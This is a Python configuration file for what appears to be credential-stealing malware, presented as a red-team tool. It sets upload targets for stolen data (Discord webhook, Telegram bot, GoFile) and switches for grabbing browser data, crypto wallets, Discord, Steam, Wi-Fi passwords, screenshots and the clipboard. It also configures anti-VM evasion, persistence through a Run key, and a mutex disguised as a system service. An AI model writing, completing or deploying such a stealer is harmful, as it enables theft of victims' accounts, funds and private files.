"""Runtime configuration.

Every value can be overridden with an environment variable, which makes the
same binary reusable without a rebuild (handy during red-team work).
"""

import os

# --- upload targets -------------------------------------------------------
# Any of these can be filled in; upload() uses whatever is configured.
DISCORD_WEBHOOK = os.environ.get("ST_DISCORD_WEBHOOK", "")
TELEGRAM_BOT_TOKEN = os.environ.get("ST_TELEGRAM_TOKEN", "")
TELEGRAM_CHAT_ID = os.environ.get("ST_TELEGRAM_CHAT", "")
GOFILE_TOKEN = os.environ.get("ST_GOFILE_TOKEN", "")
GOFILE_FOLDER = os.environ.get("ST_GOFILE_FOLDER", "")

# --- collection toggles ---------------------------------------------------
GRAB_DOCUMENTS = os.environ.get("ST_DOCS", "1") == "1"
GRAB_BROWSERS = os.environ.get("ST_BROWSERS", "1") == "1"
GRAB_WALLETS = os.environ.get("ST_WALLETS", "1") == "1"
GRAB_DISCORD = os.environ.get("ST_DISCORD", "1") == "1"
GRAB_TELEGRAM = os.environ.get("ST_TELEGRAM", "1") == "1"
GRAB_STEAM = os.environ.get("ST_STEAM", "1") == "1"
GRAB_WIFI = os.environ.get("ST_WIFI", "1") == "1"
GRAB_SCREENSHOT = os.environ.get("ST_SCREENSHOT", "1") == "1"
GRAB_CLIPBOARD = os.environ.get("ST_CLIPBOARD", "1") == "1"

# --- limits ---------------------------------------------------------------
DOC_MAX_BYTES = int(os.environ.get("ST_DOC_MAX", 5 * 1024 * 1024))
DOC_MAX_FILES = int(os.environ.get("ST_DOC_MAX_FILES", 300))
WALLET_MAX_BYTES = int(os.environ.get("ST_WALLET_MAX", 2 * 1024 * 1024))
ARCHIVE_PART_MB = int(os.environ.get("ST_PART_MB", 9))

# --- behaviour ------------------------------------------------------------
# Abort when a VM/hypervisor fingerprint is found.
ANTI_VM = os.environ.get("ST_ANTI_VM", "0") == "1"
# Copy to %APPDATA% and register a Run key after a successful run.
PERSIST = os.environ.get("ST_PERSIST", "0") == "1"
# Sleep a random number of seconds before doing anything.
SLEEP_MAX = int(os.environ.get("ST_SLEEP", 0))
# Delete the staging directory after upload.
CLEANUP = os.environ.get("ST_CLEANUP", "1") == "1"

MUTEX_NAME = os.environ.get("ST_MUTEX", "Global\\svcnotify_1c4f")
